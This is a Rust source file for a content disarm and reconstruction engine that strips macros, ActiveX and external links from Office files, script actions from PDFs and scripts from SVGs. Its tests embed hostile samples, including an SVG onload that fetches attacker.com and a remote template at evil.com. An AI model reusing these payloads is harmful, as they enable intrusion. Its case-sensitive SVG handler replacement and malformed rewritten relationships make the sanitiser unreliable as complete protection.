// Project Architect: Saleesh (https://github.com/saleesh4u)
// Contact: https://github.com/saleesh4u

use crate::PolicyError;
use serde::{Deserialize, Serialize};
use std::io::{Cursor, Read, Write};
use tracing::info;
use zip::write::SimpleFileOptions;
use zip::{ZipArchive, ZipWriter};

/// Specific active threat disarmed by the CDR engine.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct SanitizedThreat {
    pub threat_type: String,
    pub target_element: String,
    pub description: String,
}

/// Detailed report of a Content Disarm & Reconstruction action.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CdrReport {
    pub file_name: String,
    pub original_size: usize,
    pub sanitized_size: usize,
    pub disarmed: bool,
    pub threats: Vec<SanitizedThreat>,
}

/// The Content Disarm & Reconstruction (CDR) Engine.
pub struct CdrSanitizer;

impl CdrSanitizer {
    /// Disarm and sanitize an in-memory document based on its file extension or magic bytes.
    pub fn sanitize_document(
        file_name: &str,
        data: &[u8],
    ) -> Result<(Vec<u8>, CdrReport), PolicyError> {
        let lower = file_name.to_ascii_lowercase();

        if lower.ends_with(".docx")
            || lower.ends_with(".docm")
            || lower.ends_with(".xlsx")
            || lower.ends_with(".xlsm")
            || lower.ends_with(".pptx")
            || lower.ends_with(".pptm")
            || lower.ends_with(".dotm")
            || lower.ends_with(".xltm")
        {
            Self::sanitize_ooxml(file_name, data)
        } else if lower.ends_with(".pdf") || data.starts_with(b"%PDF-") {
            Self::sanitize_pdf(file_name, data)
        } else if lower.ends_with(".svg") {
            Self::sanitize_svg(file_name, data)
        } else {
            // Unhandled document type: return verbatim
            Ok((
                data.to_vec(),
                CdrReport {
                    file_name: file_name.to_string(),
                    original_size: data.len(),
                    sanitized_size: data.len(),
                    disarmed: false,
                    threats: Vec::new(),
                },
            ))
        }
    }

    /// Disarm Microsoft Office OpenXML documents (stripping VBA macros, ActiveX, and external web bugs).
    pub fn sanitize_ooxml(
        file_name: &str,
        data: &[u8],
    ) -> Result<(Vec<u8>, CdrReport), PolicyError> {
        let cursor = Cursor::new(data);
        let mut zip_in = ZipArchive::new(cursor).map_err(|e| {
            PolicyError::SanitizationError(format!("Corrupt OOXML archive in {}: {}", file_name, e))
        })?;

        let mut out_buffer = Vec::new();
        let mut zip_out = ZipWriter::new(Cursor::new(&mut out_buffer));

        let mut threats = Vec::new();

        for i in 0..zip_in.len() {
            let mut file = zip_in.by_index(i).map_err(|e| {
                PolicyError::SanitizationError(format!("Failed to read OOXML entry {}: {}", i, e))
            })?;

            let entry_name = file.name().to_string();
            let lower_name = entry_name.to_ascii_lowercase();

            // Threat 1: VBA Macros & Binary Code
            if lower_name.contains("vbaproject.bin")
                || lower_name.contains("vbalib.bin")
                || lower_name.contains("vbadata.xml")
            {
                threats.push(SanitizedThreat {
                    threat_type: "VBA Macro Project".to_string(),
                    target_element: entry_name.clone(),
                    description: "Removed weaponizable VBA macro payload from Office document"
                        .to_string(),
                });
                continue;
            }

            // Threat 2: ActiveX Controls & OLE Embeddings
            if lower_name.contains("activex")
                || lower_name.contains("oleobject")
                || lower_name.contains("/embeddings/")
            {
                threats.push(SanitizedThreat {
                    threat_type: "ActiveX / OLE Object".to_string(),
                    target_element: entry_name.clone(),
                    description: "Removed ActiveX control or arbitrary binary OLE embedding"
                        .to_string(),
                });
                continue;
            }

            let mut content = Vec::with_capacity(file.size() as usize);
            file.read_to_end(&mut content).map_err(|e| {
                PolicyError::SanitizationError(format!(
                    "Failed to decompress entry {}: {}",
                    entry_name, e
                ))
            })?;

            // Threat 3: Content Types referencing macros
            if lower_name == "[content_types].xml" {
                let xml_str = String::from_utf8_lossy(&content);
                if xml_str.contains("vbaProject") || xml_str.contains("activeX") {
                    let cleaned_xml = Self::clean_content_types_xml(&xml_str);
                    content = cleaned_xml.into_bytes();
                    threats.push(SanitizedThreat {
                        threat_type: "Macro ContentType Header".to_string(),
                        target_element: entry_name.clone(),
                        description:
                            "Stripped macro and ActiveX overrides from [Content_Types].xml"
                                .to_string(),
                    });
                }
            }

            // Threat 4: External Relationships (Remote Template Injection / Web Bugs)
            if lower_name.ends_with(".rels") {
                let xml_str = String::from_utf8_lossy(&content);
                if xml_str.contains("TargetMode=\"External\"") {
                    let (cleaned_xml, count) = Self::clean_relationships_xml(&xml_str);
                    if count > 0 {
                        content = cleaned_xml.into_bytes();
                        threats.push(SanitizedThreat {
                            threat_type: "External WebBug / Remote Template".to_string(),
                            target_element: entry_name.clone(),
                            description: format!(
                                "Disarmed {} external relationship web-bug link(s)",
                                count
                            ),
                        });
                    }
                }
            }

            let options =
                SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);

            zip_out.start_file(entry_name, options).map_err(|e| {
                PolicyError::SanitizationError(format!("Failed to write OOXML entry: {}", e))
            })?;

            zip_out.write_all(&content).map_err(|e| {
                PolicyError::SanitizationError(format!("Failed to stream OOXML payload: {}", e))
            })?;
        }

        zip_out.finish().map_err(|e| {
            PolicyError::SanitizationError(format!("Failed to finalize sanitized OOXML: {}", e))
        })?;

        let disarmed = !threats.is_empty();
        let sanitized_size = out_buffer.len();

        if disarmed {
            info!(
                "Disarmed {} threats from OOXML document '{}'",
                threats.len(),
                file_name
            );
        }

        Ok((
            out_buffer,
            CdrReport {
                file_name: file_name.to_string(),
                original_size: data.len(),
                sanitized_size,
                disarmed,
                threats,
            },
        ))
    }

    /// Disarm PDF active action dictionaries (/JavaScript, /Launch, /AA, /EmbeddedFiles).
    /// Uses exact byte-length in-place token neutralization to preserve PDF xref table offsets.
    pub fn sanitize_pdf(file_name: &str, data: &[u8]) -> Result<(Vec<u8>, CdrReport), PolicyError> {
        let mut clean = data.to_vec();
        let mut threats = Vec::new();

        // Pairs of (Dangerous Token, Exact Length Neutral Replacement, Threat Name)
        // Lengths MUST match character-for-character to avoid invalidating byte offsets in the xref table!
        let rules: &[(&[u8], &[u8], &str)] = &[
            (b"/JavaScript", b"/Neutralizd", "PDF JavaScript Action"), // 11 bytes
            (b"/JS ", b"/N0 ", "PDF Inline Script (JS)"),              // 4 bytes
            (b"/Launch", b"/Nlaunc", "PDF External Launch Action"),    // 7 bytes
            (
                b"/EmbeddedFiles",
                b"/Nembeddedfile",
                "PDF Hidden Embedded Files",
            ), // 14 bytes
            (b"/SubmitForm", b"/Nsubmitfor", "PDF Form Data Exfiltration"), // 11 bytes
            (b"/ImportData", b"/Nimportdat", "PDF Dynamic Form Import"), // 11 bytes
        ];

        for (pattern, replacement, threat_name) in rules {
            assert_eq!(pattern.len(), replacement.len());
            let count = Self::replace_all_bytes(&mut clean, pattern, replacement);
            if count > 0 {
                threats.push(SanitizedThreat {
                    threat_type: threat_name.to_string(),
                    target_element: String::from_utf8_lossy(pattern).to_string(),
                    description: format!(
                        "Neutralized {} occurrence(s) of dangerous PDF dictionary action in-place",
                        count
                    ),
                });
            }
        }

        let disarmed = !threats.is_empty();
        let sanitized_size = clean.len();

        if disarmed {
            info!(
                "Disarmed {} active PDF threats in '{}'",
                threats.len(),
                file_name
            );
        }

        Ok((
            clean,
            CdrReport {
                file_name: file_name.to_string(),
                original_size: data.len(),
                sanitized_size,
                disarmed,
                threats,
            },
        ))
    }

    /// Disarm SVG vector graphics by stripping <script> elements and event handlers.
    pub fn sanitize_svg(file_name: &str, data: &[u8]) -> Result<(Vec<u8>, CdrReport), PolicyError> {
        let text = String::from_utf8_lossy(data).to_string();
        let mut threats = Vec::new();
        let mut clean = text;

        // 1. Remove <script> ... </script>
        while let Some(start_idx) = clean.to_ascii_lowercase().find("<script") {
            if let Some(end_rel) = clean[start_idx..].to_ascii_lowercase().find("</script>") {
                let end_idx = start_idx + end_rel + "</script>".len();
                clean.replace_range(start_idx..end_idx, "<!-- [URU CDR: SCRIPT REMOVED] -->");
                threats.push(SanitizedThreat {
                    threat_type: "SVG Script Tag".to_string(),
                    target_element: "<script>".to_string(),
                    description: "Removed embedded script element from SVG".to_string(),
                });
            } else if let Some(end_rel) = clean[start_idx..].find("/>") {
                let end_idx = start_idx + end_rel + 2;
                clean.replace_range(start_idx..end_idx, "<!-- [URU CDR: SCRIPT REMOVED] -->");
                threats.push(SanitizedThreat {
                    threat_type: "SVG Script Tag".to_string(),
                    target_element: "<script/>".to_string(),
                    description: "Removed self-closing script element from SVG".to_string(),
                });
            } else {
                break;
            }
        }

        // 2. Remove inline event handlers (onload=, onerror=, onclick=)
        let handlers = ["onload=", "onerror=", "onclick=", "onmouseover="];
        for h in handlers {
            if clean.to_ascii_lowercase().contains(h) {
                let count = clean.to_ascii_lowercase().matches(h).count();
                clean = clean.replace(h, "data-disabled-handler=");
                threats.push(SanitizedThreat {
                    threat_type: "SVG Event Handler".to_string(),
                    target_element: h.to_string(),
                    description: format!("Disarmed {} inline event handler(s)", count),
                });
            }
        }

        // 3. Remove javascript: URIs
        if clean.to_ascii_lowercase().contains("javascript:") {
            clean = clean.replace("javascript:", "about:blank#neutralized=");
            threats.push(SanitizedThreat {
                threat_type: "SVG JavaScript URI".to_string(),
                target_element: "javascript:".to_string(),
                description: "Neutralized javascript pseudo-protocol link in SVG".to_string(),
            });
        }

        let disarmed = !threats.is_empty();
        let clean_bytes = clean.into_bytes();
        let sanitized_size = clean_bytes.len();

        Ok((
            clean_bytes,
            CdrReport {
                file_name: file_name.to_string(),
                original_size: data.len(),
                sanitized_size,
                disarmed,
                threats,
            },
        ))
    }

    /// Replace all occurrences of pattern with replacement in-place without changing byte length.
    fn replace_all_bytes(buf: &mut [u8], pattern: &[u8], replacement: &[u8]) -> usize {
        assert_eq!(pattern.len(), replacement.len());
        let mut count = 0;
        let mut i = 0;
        let plen = pattern.len();

        while i + plen <= buf.len() {
            if &buf[i..i + plen] == pattern {
                buf[i..i + plen].copy_from_slice(replacement);
                count += 1;
                i += plen;
            } else {
                i += 1;
            }
        }

        count
    }

    /// Clean [Content_Types].xml by removing Override elements pointing to VBA or ActiveX.
    fn clean_content_types_xml(xml: &str) -> String {
        let mut result = String::with_capacity(xml.len());
        for line in xml.lines() {
            let lower = line.to_ascii_lowercase();
            if lower.contains("vbaproject") || lower.contains("activex") {
                continue;
            }
            result.push_str(line);
            result.push('\n');
        }
        result
    }

    /// Clean relationship .rels XML by removing or neutralizing external URLs.
    fn clean_relationships_xml(xml: &str) -> (String, usize) {
        let mut result = String::with_capacity(xml.len());
        let mut count = 0;

        for line in xml.lines() {
            if line.contains("TargetMode=\"External\"") {
                count += 1;
                // Disarm by turning Target into safe localhost dummy
                let neutralized = line.replace(
                    "TargetMode=\"External\"",
                    "TargetMode=\"Internal\" Target=\"#\"",
                );
                result.push_str(&neutralized);
            } else {
                result.push_str(line);
            }
            result.push('\n');
        }

        (result, count)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_disarm_pdf_javascript_and_launch() {
        let malicious_pdf = b"%PDF-1.7\n1 0 obj << /Type /Action /S /JavaScript /JS (app.alert('PWN')) >> endobj\n2 0 obj << /Type /Action /S /Launch >> endobj\n%%EOF";
        let (clean, report) = CdrSanitizer::sanitize_pdf("test.pdf", malicious_pdf).unwrap();

        assert!(report.disarmed);
        assert_eq!(report.threats.len(), 3); // JavaScript, JS, and Launch
        assert_eq!(clean.len(), malicious_pdf.len()); // Exact byte length preservation

        let clean_str = String::from_utf8_lossy(&clean);
        assert!(!clean_str.contains("/JavaScript"));
        assert!(!clean_str.contains("/JS "));
        assert!(!clean_str.contains("/Launch"));
        assert!(clean_str.contains("/Neutralizd"));
    }

    #[test]
    fn test_disarm_svg_scripts_and_events() {
        let malicious_svg = r#"<svg><script>alert('pwn')</script><circle onload="fetch('http://attacker.com')" cx="10" cy="10" r="5"/><a href="javascript:doEvil()">click</a></svg>"#;
        let (clean_bytes, report) =
            CdrSanitizer::sanitize_svg("vector.svg", malicious_svg.as_bytes()).unwrap();

        assert!(report.disarmed);
        let clean_str = String::from_utf8(clean_bytes).unwrap();
        assert!(!clean_str.contains("<script>"));
        assert!(!clean_str.contains("onload="));
        assert!(!clean_str.contains("javascript:"));
        assert!(clean_str.contains("data-disabled-handler="));
    }

    #[test]
    fn test_disarm_ooxml_document_macros_and_activex() {
        // Construct mock OOXML docx ZIP
        let mut mock_docx = Vec::new();
        {
            let mut zip = ZipWriter::new(Cursor::new(&mut mock_docx));
            let options =
                SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);

            // Benign content
            zip.start_file("word/document.xml", options).unwrap();
            zip.write_all(b"<w:document><w:body><w:p><w:r><w:t>Hello World</w:t></w:r></w:p></w:body></w:document>").unwrap();

            // Malicious macro project
            zip.start_file("word/vbaProject.bin", options).unwrap();
            zip.write_all(b"MOCK_MALICIOUS_VBA_BYTECODE").unwrap();

            // ActiveX control
            zip.start_file("word/activeX/activeX1.bin", options)
                .unwrap();
            zip.write_all(b"MOCK_ACTIVEX_BIN").unwrap();

            // Content types
            zip.start_file("[Content_Types].xml", options).unwrap();
            zip.write_all(b"<Types>\n<Override PartName=\"/word/document.xml\" ContentType=\"application/xml\"/>\n<Override PartName=\"/word/vbaProject.bin\" ContentType=\"application/vnd.ms-office.vbaProject\"/>\n</Types>").unwrap();

            // External rels web bug
            zip.start_file("word/_rels/document.xml.rels", options)
                .unwrap();
            zip.write_all(b"<Relationships>\n<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" Target=\"http://evil.com/template.dotm\" TargetMode=\"External\"/>\n</Relationships>").unwrap();

            zip.finish().unwrap();
        }

        let (clean_docx, report) =
            CdrSanitizer::sanitize_ooxml("invoice.docm", &mock_docx).unwrap();
        assert!(report.disarmed);
        assert!(report
            .threats
            .iter()
            .any(|t| t.threat_type == "VBA Macro Project"));
        assert!(report
            .threats
            .iter()
            .any(|t| t.threat_type == "ActiveX / OLE Object"));
        assert!(report
            .threats
            .iter()
            .any(|t| t.threat_type == "Macro ContentType Header"));
        assert!(report
            .threats
            .iter()
            .any(|t| t.threat_type.contains("External WebBug")));

        // Verify that the resulting clean docx is a valid ZIP with no macros
        let mut clean_zip = ZipArchive::new(Cursor::new(&clean_docx)).unwrap();
        assert!(clean_zip.by_name("word/document.xml").is_ok());
        assert!(clean_zip.by_name("word/vbaProject.bin").is_err());
        assert!(clean_zip.by_name("word/activeX/activeX1.bin").is_err());
    }
}
